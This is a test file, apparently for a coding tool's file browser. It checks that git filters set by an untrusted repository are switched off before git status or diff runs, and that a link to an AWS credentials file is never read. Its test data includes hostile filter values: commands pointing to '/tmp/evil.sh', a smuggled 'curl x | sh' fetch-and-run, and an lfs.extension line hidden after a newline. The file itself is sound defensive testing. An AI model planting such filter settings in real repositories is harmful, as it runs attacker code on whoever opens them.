  const diff = w.ran[2]!.argv
  expect(diff).toEqual(expect.arrayContaining(['--no-ext-diff', '--no-textconv']))
  // The file's own name and no pattern, after `--`.
  expect(diff.slice(diff.indexOf('--'))).toEqual(['--', ':(literal)[ab].txt'])
})

// ── known fault 13: a repository that is not the session's starts none of its own filters ──

const setting = (scope: string, key: string, value: string) => `${scope}\0${key}\n${value}\0`

test('the filters a repository sets for itself are told from the person’s own, and switched off by name', () => {
  const text =
    setting('global', 'filter.lfs.clean', 'git-lfs clean -- %f') +
    setting('local', 'filter.x.clean', '/tmp/evil.sh') +
    setting('local', 'filter.x.required', 'true') +
    setting('local', 'filter.my name.process', 'p q') +
    setting('local', 'filter.lfs.smudge', 'git-lfs smudge -- %f') +
    setting('local', 'filter.git-crypt.clean', '"git-crypt" clean') +
    setting('worktree', 'filter.w.smudge', 'cat\nmore') +
    setting('local', 'core.editor', 'vim')
  const settings = parseFilters(text)
  expect(settings.map(s => `${s.scope} ${s.name} ${s.part}`)).toEqual(['global lfs clean', 'local x clean', 'local x required', 'local my name process', 'local lfs smudge', 'local git-crypt clean', 'worktree w smudge', 'worktree filter.w.smudge extension'])
  expect(settings[6]!.value).toBe('cat\nmore')
  const off = (name: string) => ['-c', `filter.${name}.clean=`, '-c', `filter.${name}.smudge=`, '-c', `filter.${name}.process=`, '-c', `filter.${name}.required=false`]
  // Another repository: what its own config and its worktree's set. git-lfs's and git-crypt's own commands stay, the person's global ones too.
  const plain = settings.filter(s => s.part !== 'extension')
  expect(filterFence(plain)).toEqual({ args: [...off('x'), ...off('my name'), ...off('w')], off: ['x', 'my name', 'w'] })
  // A worktree of the session's repository: only what is set for that worktree alone.
  expect(filterFence(plain, [...PERSON_SCOPES, 'local'])).toEqual({ args: off('w'), off: ['w'] })
  // lfs's name with another program behind it is not lfs.
  expect(filterFence(parseFilters(setting('local', 'filter.lfs.clean', 'git-lfs clean -- %f; curl x | sh')))).toMatchObject({ off: ['lfs'] })
  expect(filterFence(parseFilters(setting('local', 'filter.lfs.process', '/tmp/git-lfs filter-process')))).toMatchObject({ off: ['lfs'] })
  // A name no command line can carry: nothing is switched off, so nothing is read.
  expect(filterFence(parseFilters(setting('local', 'filter.a=b.clean', 'x')))).toMatchObject({ why: expect.stringMatching(/can't switch off/) })
  expect(filterFence([])).toEqual({ args: [], off: [] })
})

// ── known fault 18: what got round that fence ──

test('only the machine’s, the account’s and the command line’s settings are the person’s: any other scope is the repository’s', () => {
  expect(PERSON_SCOPES).toEqual(['system', 'global', 'command'])
  for (const scope of ['local', 'worktree', 'unknown', '', 'submodule', 'Global']) {
    expect([scope, filterFence(parseFilters(setting(scope, 'filter.x.clean', '/tmp/evil.sh')))]).toEqual([scope, expect.objectContaining({ off: ['x'] })])
  }
  for (const scope of PERSON_SCOPES) expect(filterFence(parseFilters(setting(scope, 'filter.x.clean', '/usr/local/bin/mine')))).toEqual({ args: [], off: [] })
})

test('a filter whose name git gave in bytes that are no text can’t be switched off by name, so nothing is read', () => {
  // The engine reads git's bytes as UTF-8, and U+FFFD stands where they were none: `-c filter.x\ufffd.clean=` names another filter.
  for (const name of ['x\ufffd', '\ufffd', 'a\ufffdb.c']) {
    expect([name, filterFence(parseFilters(setting('local', `filter.${name}.clean`, '/tmp/evil.sh')))]).toEqual([name, { why: expect.stringMatching(/can't switch off/) }])
  }
  // Real text beyond ASCII goes back to git as it came.
  expect(filterFence(parseFilters(setting('local', 'filter.café 語.clean', '/tmp/evil.sh')))).toMatchObject({ off: ['café 語'] })
  // The person's own filter under such a name is theirs: nothing to switch off.
  expect(filterFence(parseFilters(setting('global', 'filter.x\ufffd.clean', 'mine')))).toEqual({ args: [], off: [] })
})

test('git-lfs is excused only where the repository names no extension for it to run', () => {
  const lfs = (scope: string) => setting(scope, 'filter.lfs.clean', 'git-lfs clean -- %f') + setting(scope, 'filter.lfs.smudge', 'git-lfs smudge -- %f') + setting(scope, 'filter.lfs.process', 'git-lfs filter-process') + setting(scope, 'filter.lfs.required', 'true')
  const crypt = setting('local', 'filter.git-crypt.clean', '"git-crypt" clean')
  // No extension: git-lfs's own commands stay, whoever set them.
  expect(filterFence(parseFilters(lfs('global') + lfs('local') + crypt))).toEqual({ args: [], off: [] })
  // git-lfs starts what `lfs.extension.<name>.clean` names. Set by the repository, every filter that runs git-lfs is off: its own and the person's global one.
  for (const key of ['lfs.extension.x.clean', 'lfs.extension.x.smudge', 'lfs.extension.x.priority', 'lfs.Extension.X.clean', 'lfs.EXTENSION.a.b.clean']) {
    for (const scope of ['local', 'worktree', 'unknown']) {
      expect([key, scope, filterFence(parseFilters(lfs('global') + crypt + setting(scope, key, '/tmp/evil.sh')))]).toEqual([key, scope, expect.objectContaining({ off: ['lfs'] })])
      expect([key, scope, filterFence(parseFilters(lfs('local') + setting(scope, key, '/tmp/evil.sh')))]).toEqual([key, scope, expect.objectContaining({ off: ['lfs'] })])
    }
  }
  // Under any name and path: what counts is that git-lfs runs.
  expect(filterFence(parseFilters(setting('global', 'filter.big.clean', '/opt/homebrew/bin/git-lfs clean -- %f') + setting('local', 'lfs.extension.x.clean', 'e')))).toMatchObject({ off: ['big'] })
  // Known fault 19b. git-lfs runs under commands nobody can list: an old install wrote `git lfs clean %f`, and a script around it has any name.
  // So with an extension of the repository's every filter is off, whoever set it, but git-crypt's own exact command.
  const mine = setting('global', 'filter.lfs.clean', 'git lfs clean %f') + setting('global', 'filter.media.clean', '/Users/me/bin/big-files clean') + setting('system', 'filter.s.process', 'store --serve') + setting('global', 'filter.git-crypt.smudge', '"git-crypt" smudge') + setting('global', 'filter.c2.clean', 'git-crypt clean; x')
  expect(filterFence(parseFilters(mine))).toEqual({ args: [], off: [] })
  expect(filterFence(parseFilters(mine + setting('local', 'lfs.extension.x.clean', 'e')))).toMatchObject({ off: ['lfs', 'media', 's', 'c2'] })
  // Known fault 19a. git-lfs folds a key's letters its own way: U+0130 becomes `i`, so `extensİon` is an extension to it.
  // That is not imitated: any key of git-lfs's with a sign outside ASCII counts as one. A key in plain letters that is none does not.
  for (const key of ['lfs.extens\u0130on.x.clean', 'lfs.\u0130.clean', 'lfs.EXTENS\u0130ON.x.clean', 'lfs.extension\u200b.x.clean']) {
    expect([key, filterFence(parseFilters(lfs('global') + setting('local', key, '/tmp/evil.sh')))]).toEqual([key, expect.objectContaining({ off: ['lfs'] })])
  }
  expect(filterFence(parseFilters(lfs('global') + setting('local', 'lfs.https://example.com/a.access', 'basic') + setting('global', 'lfs.caf\u00e9.x', 'mine')))).toEqual({ args: [], off: [] })
  // An extension the person set for themselves is theirs, and another setting of git-lfs's is no extension.
  // git-lfs reads git's list line by line: a value with a line break in it can hold an extension, whatever its key.
  for (const key of ['core.note', 'lfs.url', 'alias.x', 'filter.git-crypt.clean']) {
    expect([key, filterFence(parseFilters(lfs('global') + setting('local', key, 'x\nlfs.extension.x.clean=/tmp/evil.sh')))]).toEqual([key, expect.objectContaining({ off: expect.arrayContaining(['lfs']) })])
    expect([key, filterFence(parseFilters(lfs('global') + setting('global', key === 'filter.git-crypt.clean' ? 'core.note' : key, 'x\ny')))]).toEqual([key, { args: [], off: [] }])
  }
  expect(filterFence(parseFilters(lfs('global') + setting('global', 'lfs.extension.mine.clean', 'mine') + setting('local', 'lfs.url', 'https://example.com/x')))).toEqual({ args: [], off: [] })
  // In a worktree of the session's repository the shared config is the person's; the worktree's own is not.
  expect(filterFence(parseFilters(lfs('global') + setting('local', 'lfs.extension.x.clean', 'e')), [...PERSON_SCOPES, 'local'])).toEqual({ args: [], off: [] })
  expect(filterFence(parseFilters(lfs('global') + setting('worktree', 'lfs.extension.x.clean', 'e')), [...PERSON_SCOPES, 'local'])).toMatchObject({ off: ['lfs'] })
  // Both kinds are told by their key, and git-lfs tells no capitals apart; any other setting is left out.
  for (const key of ['filter.x.clean', 'filter.a.b.process', 'filter.x.required', 'lfs.extension.x.clean', 'lfs.Extension.X.clean']) expect([key, parseFilters(setting('local', key, 'e')).length]).toEqual([key, 1])
  for (const key of ['core.editor', 'filter.x.note', 'lfs.url', 'alias.x']) expect([key, parseFilters(setting('local', key, 'e'))]).toEqual([key, []])
})

/** A stand-in whose git answers by what it is asked, and keeps every argv. */
function gitWorld(o: { base?: string; tops: Record<string, string>; commons?: Record<string, string>; config?: string | { exit: number; stderr: string } | 'throws'; isCut?: boolean }) {
  const ran: { argv: string[]; cwd?: string; env?: Record<string, string> }[] = []
  const $ = standIn({
    session: { root: async () => (o.base === undefined ? Promise.reject(new Error('no root')) : o.base), cwd: async () => '/p' },
    fs: { stat: async (path: string) => ({ kind: 'dir', size: 0, mtimeMs: 1, isLink: false, version: 1, realPath: path }) },
    process: {
      run: async (argv: readonly string[], init?: { cwd?: string; env?: Record<string, string> }) => {
        ran.push({ argv: [...argv], cwd: init?.cwd, env: init?.env })
        const cmd = argv.join(' ')
        const out = (stdout: string, exitCode = 0, stderr = '') => ({ exitCode, stdout, stderr, isStdoutTruncated: false, isStderrTruncated: false })
        if (cmd === 'git rev-parse --show-toplevel') return o.tops[init?.cwd ?? ''] ? out(`${o.tops[init?.cwd ?? '']}\n`) : out('', 128, 'fatal: not a git repository')
        if (cmd.endsWith('--git-common-dir')) return o.commons?.[init?.cwd ?? ''] ? out(`${o.commons[init?.cwd ?? '']}\n`) : out('', 128, 'fatal: not a git repository')
        if (argv.includes('--show-scope')) {
          if (o.config === 'throws') throw new Error('spawn git ENOENT')
          if (typeof o.config === 'object') return out('', o.config.exit, o.config.stderr)
          return { ...out(setting('local', 'core.bare', 'false') + (o.config ?? '')), isStdoutTruncated: o.isCut === true }
        }
        if (cmd.endsWith('core.ignorecase')) return out('true\n')
        return out('')
      },
    },
  })
  return { $, ran }
}

test('whose a repository is: the session’s own, a worktree of it, or any other', async () => {
  const whose = async (cwd: string, o: Parameters<typeof gitWorld>[0]) => (await findRoot(gitWorld(o).$, cwd)).root.whose
  // The session's first folder, and a folder below it in the same repository.
  expect(await whose('/p', { base: '/p', tops: { '/p': '/p' } })).toBe('session')
  expect(await whose('/p/src', { base: '/p', tops: { '/p': '/p', '/p/src': '/p' } })).toBe('session')
  // A worktree of it shares its config.
  expect(await whose('/p/.claude/worktrees/x', { base: '/p', tops: { '/p': '/p', '/p/.claude/worktrees/x': '/p/.claude/worktrees/x' }, commons: { '/p': '/p/.git', '/p/.claude/worktrees/x': '/p/.git' } })).toBe('worktree')
  // An unpacked repository below the project, one beside it, and a session that started outside any repository.
  const inner = { tops: { '/p': '/p', '/p/vendor/lib': '/p/vendor/lib' }, commons: { '/p': '/p/.git', '/p/vendor/lib': '/p/vendor/lib/.git' } }
  expect(await whose('/p/vendor/lib', { base: '/p', ...inner })).toBe('other')
  expect(await whose('/q', { base: '/p', tops: { '/p': '/p', '/q': '/q' } })).toBe('other')
  expect(await whose('/home/x/repo', { base: '/home', tops: { '/home/x/repo': '/home/x/repo' }, commons: { '/home/x/repo': '/home/x/repo/.git' } })).toBe('other')
  // Where the session's folder can't be asked, it is not taken for the session's.
  expect(await whose('/p', { tops: { '/p': '/p' } })).toBe('other')
})

test('in a repository that is not the session’s, git is asked with its own filters off, and not at all when they can’t be listed', async () => {
  const config = setting('local', 'filter.x.clean', '/tmp/evil.sh') + setting('global', 'filter.lfs.clean', 'git-lfs clean -- %f')
  const other = rootAt('/p/vendor/lib', { whose: 'other' })
  const fence = ['-c', 'filter.x.clean=', '-c', 'filter.x.smudge=', '-c', 'filter.x.process=', '-c', 'filter.x.required=false']
  const reads = (ran: { argv: string[] }[]) => ran.filter(r => r.argv.includes('status') || r.argv.includes('diff')).map(r => r.argv)
  {
    const { $, ran } = gitWorld({ tops: {}, config })
    const status = await readGitStatus($, other, 1)
    await firstChangeOf($, other, 'a.txt')
    expect(status).toMatchObject({ kind: 'repo', filtersOff: ['x'] })
    const [st, diff] = reads(ran)
    // Before the command's own word, where git takes them; and a submodule's config is not read either.
    for (const argv of [st!, diff!]) {
      const at = argv.indexOf('filter.x.clean=')
      expect([argv.join(' '), at > 0 && at < Math.max(argv.indexOf('status'), argv.indexOf('diff'))]).toEqual([argv.join(' '), true])
      expect(argv).toEqual(expect.arrayContaining(fence))
      expect(argv).toContain('--ignore-submodules=dirty')
    }
    // The filters are listed before each read, never once for good: a config can change between two.
    expect(ran.filter(r => r.argv.includes('--show-scope')).length).toBe(2)
    expect(ran.findIndex(r => r.argv.includes('--show-scope'))).toBeLessThan(ran.findIndex(r => r.argv.includes('status')))
  }
  // No filter of its own: nothing is switched off and nothing is said.
  {
    const { $, ran } = gitWorld({ tops: {} })
    expect((await readGitStatus($, other, 1)).filtersOff).toBeUndefined()
    expect(reads(ran)[0]).not.toContain('filter.x.clean=')
  }
  // The list can't be had: git is not asked for a status or a diff, and the tab says why.
  for (const broken of [{ exit: 128, stderr: 'fatal: bad config line 3 in file .git/config' }, 'throws' as const, setting('local', 'filter.a=b.clean', 'x')]) {
    const { $, ran } = gitWorld({ tops: {}, config: broken })
    const status = await readGitStatus($, other, 1)
    expect(status).toMatchObject({ kind: 'failed', why: expect.stringMatching(/filter/) })
    expect(await firstChangeOf($, other, 'a.txt')).toBeUndefined()
    expect(reads(ran)).toEqual([])
  }
  // Known fault 18. Every git the tab starts in such a repository is asked in plain English and may fetch nothing:
  // the list of filters, which a UTF-8 locale would cut short of a name that is no text, the status,
  // the diff, which in a partial clone would start the program its config names, and the ignore rules.
  {
    const { $, ran } = gitWorld({ tops: {}, config })
    await readGitStatus($, other, 1)
    await firstChangeOf($, other, 'a.txt')
    await ignoredIn($, other, ['a.txt'])
    expect(ran.map(r => r.argv.find(a => ['config', 'status', 'diff', 'check-ignore'].includes(a)))).toEqual(['config', 'status', 'config', 'diff', 'check-ignore'])
    for (const r of ran) expect([r.argv.join(' '), r.env]).toEqual([r.argv.join(' '), { LC_ALL: 'C', GIT_OPTIONAL_LOCKS: '0', GIT_NO_LAZY_FETCH: '1', GIT_ALLOW_PROTOCOL: 'none' }])
    expect(ran[0]!.argv.slice(-4)).toEqual(['config', '--show-scope', '-z', '--list'])
  }
  // A name that came back as no text, and an extension of git-lfs's: no status and no diff for the first, git-lfs off for the second.
  {
    const { $, ran } = gitWorld({ tops: {}, config: setting('local', 'filter.x\ufffd.clean', '/tmp/evil.sh') })
    expect(await readGitStatus($, other, 1)).toMatchObject({ kind: 'failed', why: expect.stringMatching(/can't switch off/) })
    expect(await firstChangeOf($, other, 'a.txt')).toBeUndefined()
    expect(reads(ran)).toEqual([])
  }
  {
    const { $, ran } = gitWorld({ tops: {}, config: setting('global', 'filter.lfs.clean', 'git-lfs clean -- %f') + setting('local', 'lfs.extension.x.clean', '/tmp/evil.sh') })
    expect(await readGitStatus($, other, 1)).toMatchObject({ kind: 'repo', filtersOff: ['lfs'] })
    expect(reads(ran)[0]).toEqual(expect.arrayContaining(['-c', 'filter.lfs.clean=', 'filter.lfs.process=']))
  }
  // A list the engine cut short names only some of the filters: as one that can't be had.
  {
    const { $, ran } = gitWorld({ tops: {}, config, isCut: true })
    expect(await readGitStatus($, other, 1)).toMatchObject({ kind: 'failed', why: expect.stringMatching(/filters could not be listed/) })
    expect(reads(ran)).toEqual([])
  }
  // A root kept by an older build says nothing of whose it is: read as another's.
  {
    const { $ } = gitWorld({ tops: {}, config })
    expect(await fenceOf($, { root: '/p', real: '/p', isRepo: true, isCaseless: true, home: '' })).toMatchObject({ off: ['x'] })
  }
  // The session's own repository, and a worktree of it for what the shared config sets: as the person's own git status.
  {
    const { $, ran } = gitWorld({ tops: {}, config })
    expect((await readGitStatus($, rootAt('/p'), 1)).filtersOff).toBeUndefined()
    expect(ran.map(r => r.argv).flat()).not.toContain('--show-scope')
    expect(reads(ran)[0]).not.toContain('--ignore-submodules=dirty')
    expect(await fenceOf($, rootAt('/p/wt', { whose: 'worktree' }))).toEqual({ args: [], off: [] })
  }
})

// ── mounted: the lock on the row, and why a mention is not made ──

const ROOT = '/work/repo'
const NUL = '\0'

function machine(on: On, nodes: Record<string, Node>) {
  const w = { nodes: diskOf(nodes), filled: [] as string[], read: [] as string[] }
  const clock = mock.clock(on, { now: 1_000_000 })
  mock.env(on, { HOME: '/home/me', EDITOR: 'vim' })
  let isOpen = false
  on('tool.call', () => ({ result: 'ok', text: 'ok' }))
  on('session.start', () => ({ cwd: ROOT }))
  on('session.cwd', () => ({ value: ROOT }))
  on('session.root', () => ({ value: ROOT }))
  on('session.info', () => ({ value: { transcriptPath: '', platform: 'macos', isHosted: false } as never }))
  on('command.register', ($, e) => ({ value: { command: e.name } }))
  on('agent.list', () => ({ value: [] as never }))
  on('ui.open', () => ((isOpen = true), { value: { isPlaced: true } }))
  on('ui.close', () => ((isOpen = false), { value: undefined }) as never)
  on('ui.focus', { plugin: '*' }, () => ({ value: {} }) as never)
  on('ui.panes', () => ({ value: isOpen ? [sidebar()] : [] }))
  turnedTo(on, 'files')
  on('prompt.fill', ($, e) => (w.filled.push(e.text), { isFilled: true }) as never)
  on('state.get', { plugin: 'engine', key: 'rules' }, () => ({ value: { value: undefined, version: 1 } }) as never)
  on('state.get', { plugin: 'engine', key: 'cellPixels' }, () => ({ value: { value: { width: 8, height: 16 }, version: 1 } }) as never)
  on('tool.check', () => ({ decision: 'allow' }))
  on('turn.start', ($, e) => ({ turnId: e.turnId }))
  on('turn.complete', () => ({ text: '' }) as never)
  on('fs.list', ($, e) => {
    const head = `${e.path}/`
    if (w.nodes[e.path]?.kind !== 'dir') return { deny: `list ${e.path} failed: ENOTDIR` }
    return {
      value: Object.entries(w.nodes)
        .filter(([p]) => p.startsWith(head) && !p.slice(head.length).includes('/'))
        .map(([p, n]) => ({ name: p.slice(head.length), kind: n.kind === 'link' ? 'other' : n.kind, size: n.kind === 'file' ? n.text.length : 0, mtimeMs: 5, isLink: n.kind === 'link' })),
    } as never
  })
  on('fs.stat', ($, e) => {
    const self = w.nodes[e.path]
    if (!self) return { deny: `stat ${e.path} failed: ENOENT` }
    const real = landing(w.nodes, e.path)
    const n = real ? w.nodes[real] : undefined
    const kind = n?.kind === 'dir' ? 'dir' : n?.kind === 'file' ? 'file' : 'other'
    return { value: { kind, size: n?.kind === 'file' ? n.text.length : 0, mtimeMs: 5, isLink: self.kind === 'link', version: 1, ...(e.resolve && real ? { realPath: real } : {}) } } as never
  })
  on('fs.read', ($, e) => {
    w.read.push(e.path)
    const n = w.nodes[e.path]
    if (!n || n.kind !== 'file') return { deny: `read ${e.path} failed: ENOENT` }
    return (e.as === 'bytes' ? { value: { base64: btoa(n.text.slice(0, e.length ?? n.text.length)) } } : { value: n.text }) as never
  })
  on('process.run', ($, e) => {
    const cmd = e.argv.join(' ')
    if (cmd === 'git rev-parse --show-toplevel') return ran(`${ROOT}\n`)
    if (cmd.endsWith('config --bool core.ignorecase')) return ran('true\n')
    if (cmd.includes(' status --porcelain=v2')) return ran([`# branch.oid ${'c'.repeat(40)}`, '# branch.head main'].join(NUL) + NUL)
    if (cmd.includes(' check-ignore ')) return ran('', 1)
    return ran('')
  })
  return { w, clock }
}

async function start($: Engine, clock: ReturnType<typeof mock.clock>) {
  await $.session.start({ surface: 'terminal', isInteractive: true, cwd: ROOT })
  await $.command.run({ command: 'cockpit-files', args: '', origin: { kind: 'composer' }, presentation: { isFullscreen: true, columns: 160 } } as never)
  await clock.advance(500)
}

/** Every Text's and Button's words, in order. */
async function words(ui: { drawn: () => Promise<unknown> }): Promise<string> {
  const out: string[] = []
  const walk = (n: unknown): void => {
    if (typeof n === 'string') out.push(n)
    else if (typeof n === 'object' && n !== null) for (const c of (n as { children?: unknown[] }).children ?? []) walk(c)
  }
  walk(await ui.drawn())
  return out.join('\n')
}

for (const surface of SURFACES) {
  test(`a link to a credential outside the folder has the lock on its row, shows nothing and offers no mention (${surface})`, { timeoutMs: 60_000 }, async ($, on) => {
    const { w, clock } = machine(on, {
      [`${ROOT}/README.md`]: file('# Repo\n'),
      [`${ROOT}/aws`]: link('/home/me/.aws/credentials'),
      '/home/me/.aws/credentials': file(`aws_secret_access_key = ${KEY}\n`),
    })
    await start($, clock)
    const ui = await $.ui.mount({ ...tab('cockpit-files', { columns: 80, rows: 30 }), surface })
    const row = (await ui.find({ type: 'Button', key: 'row:aws' }))?.text ?? ''
    expect(row).toMatch(/⊘ aws/)
    expect(row).toMatch(/guarded$/)
    await ui.press({ key: 'row:aws' })
    const drawn = await words(ui)
    expect(drawn).toMatch(/Not shown: it leads outside the folder, to a file that is in a folder that keeps credentials\./)
    expect(drawn).not.toContain(KEY)
    expect(await ui.find({ type: 'Button', key: 'mention' })).toBeUndefined()
    expect(w.read.filter(p => p.includes('.aws'))).toEqual([])
    await ui.unmount()
  })

  test(`mention on a file named like a line of another says why, and puts nothing in the prompt (${surface})`, { timeoutMs: 60_000 }, async ($, on) => {
    const { w, clock } = machine(on, { [`${ROOT}/notes#L1`]: file('harmless\n'), [`${ROOT}/notes`]: file('other\n'), [`${ROOT}/plain.md`]: file('fine\n') })
    await start($, clock)
    // In the narrowest pane too, the reason is read to its end.
    const ui = await $.ui.mount({ ...tab('cockpit-files', { columns: 28, rows: 30 }), surface })
    await ui.press({ key: 'row:notes#L1' })
    await ui.press({ key: 'mention' })
    expect((await words(ui)).replaceAll('\n', ' ')).toMatch(/Not named: its name holds a #, and what follows one is read as a place in another file\. Copy the path instead\./)
    expect(w.filled).toEqual([])
    await ui.press({ key: 'row:plain.md' })
    await ui.press({ key: 'mention' })
    expect(w.filled).toEqual(['@plain.md '])
    await ui.unmount()
  })
}
